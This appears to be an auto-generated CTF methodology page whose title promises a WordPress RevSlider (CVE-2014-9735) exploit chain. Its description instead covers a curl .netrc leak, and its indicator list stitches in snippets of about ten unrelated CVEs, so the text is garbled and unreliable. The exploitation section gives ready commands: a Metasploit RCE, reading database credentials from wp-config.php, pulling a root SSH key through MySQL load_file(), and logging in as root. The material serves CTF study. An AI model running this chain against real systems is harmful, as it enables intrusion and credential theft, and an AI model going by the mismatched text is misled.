# CTF Web - CVEs & Browser Vulnerabilities - CVE-2014-9735: WordPress RevSlider Upload + MySQL load file() SSH Pivot (TAMUctf 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC19826EAAF4653F`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/cves.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2025-29927-nextjs-middleware-bypass
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF Skills
**Difficulty:** 

## Description

When curl uses a .netrc file and follows an HTTP redirect, it can leak the first host's password to the redirect destination only if the .netrc has a bare default entry with no login/password:

## Concept

When curl uses a .netrc file and follows an HTTP redirect, it can leak the first host's password to the redirect destination only if the .netrc has a bare default entry with no login/password:

## Objective

Apply the documented CVE-2014-9735: WordPress RevSlider Upload + MySQL load file() SSH Pivot (TAMUctf 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- Affected: Next.js < 14.2.25, also 15.x < 15.2.3
- CVE-2025-29927: Next.js Middleware Bypass
- When curl uses a .netrc file and follows an HTTP redirect, it can leak the first host's password to the redirect destination only if the .netrc has a bare default entry with no log
- CVE-2025-0167: Curl .netrc Credential Leakage
- Affected: Uvicorn (FastAPI default ASGI server) — reported but ignored.
- Uvicorn CRLF Injection (Unpatched N-Day)
- Affected: Python urllib — urlsplit vs urlretrieve inconsistency.
- Python urllib Scheme Validation Bypass (0-Day)
- Chrome fetches linked resource with full referrer URL → leaks tokens from /auth/callback?token=<REDACTED_SECRET>
- Chrome Referrer Leak via Link Header (2025)
- Escape sequences and newlines in values: See ctf-misc/pyjails.md for PYTHONWARNINGS technique details.
- Python python-dotenv Injection
- . Both reduce to Function(decoded_string)().
- AAEncode/JJEncode JS Deobfuscation (0xFun 2026)
- Affected: WeasyPrint (multiple versions)
- CVE-2024-28184: WeasyPrint Attachment SSRF / File Read
- Affected: PaperCut NG < 22.0.9 (CVSS 9.8)
- CVE-2023-27350: PaperCut NG Authentication Bypass + RCE (Bamboo HTB)
- Apache 2.2.x (before 2.2.22) reflects cookies in 400 Bad Request error pages, bypassing HttpOnly flag protection. Chain with XSS to exfiltrate session cookies.
- CVE-2012-0053: Apache HttpOnly Cookie Leak via 400 Bad Request (RC3 CTF 2016)
- Affected: WordPress Slider Revolution (RevSlider) plugin <= 3.0.95 — arbitrary file upload via update_plugin admin-ajax action, exploitable unauthenticated.
- CVE-2014-9735: WordPress RevSlider Upload + MySQL load file() SSH Pivot (TAMUctf 2019)

## Tools

curl, file, python

## Phases

### analysis: Recognize CVE-2014-9735: WordPress RevSlider Upload + MySQL load file() SSH Pivot (TAMUctf 2019)

Affected: WordPress Slider Revolution (RevSlider) plugin <= 3.0.95 — arbitrary file upload via update_plugin admin-ajax action, exploitable unauthenticated.

### exploitation: CVE-2014-9735: WordPress RevSlider Upload + MySQL load file() SSH Pivot (TAMUctf 2019)

Apply the documented cve-2014-9735: wordpress revslider upload + mysql load file() ssh pivot (tamuctf 2019) technique with challenge-specific parameters and inspect the result.

```bash
# 1. RCE via RevSlider upload (Metasploit module)
msfconsole -q -x "use exploit/unix/webapp/wp_revslider_upload_execute; \
  set RHOSTS {target_ip}; set LHOST tun0; exploit"

# 2. From the meterpreter shell, steal DB creds from wp-config.php
cat /var/www/wp-config.php | grep -E "DB_(NAME|USER|PASSWORD|HOST)"
# -> DB_USER='wordpress', DB_PASSWORD='0NYa6PBH52y86C', DB_HOST='{target_ip}'

# 3. Pivot: connect as the DB user and read any world-readable file with load_file()
mysql -h {target_ip} -u wordpress --password=<REDACTED_SECRET>' \
      -e "SELECT load_file('/backup/id_rsa')"
#   (requires FILE privilege, granted to the WP user on older default stacks)

# 4. Use the exfiltrated key to SSH into the target as root
chmod 400 rsa.key
ssh -i rsa.key root@{target_ip}
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/cves.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2025-29927-nextjs-middleware-bypass
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2025-0167-curl-netrc-credential-leakage
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#uvicorn-crlf-injection-unpatched-n-day
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#python-urllib-scheme-validation-bypass-0-day
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#chrome-referrer-leak-via-link-header-2025
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#python-python-dotenv-injection
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#aaencodejjencode-js-deobfuscation-0xfun-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2024-28184-weasyprint-attachment-ssrf-file-read
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2023-27350-papercut-ng-authentication-bypass-rce-bamboo-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2012-0053-apache-httponly-cookie-leak-via-400-bad-request-rc3-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/cves.md#cve-2014-9735-wordpress-revslider-upload-mysql-load-file-ssh-pivot-tamuctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
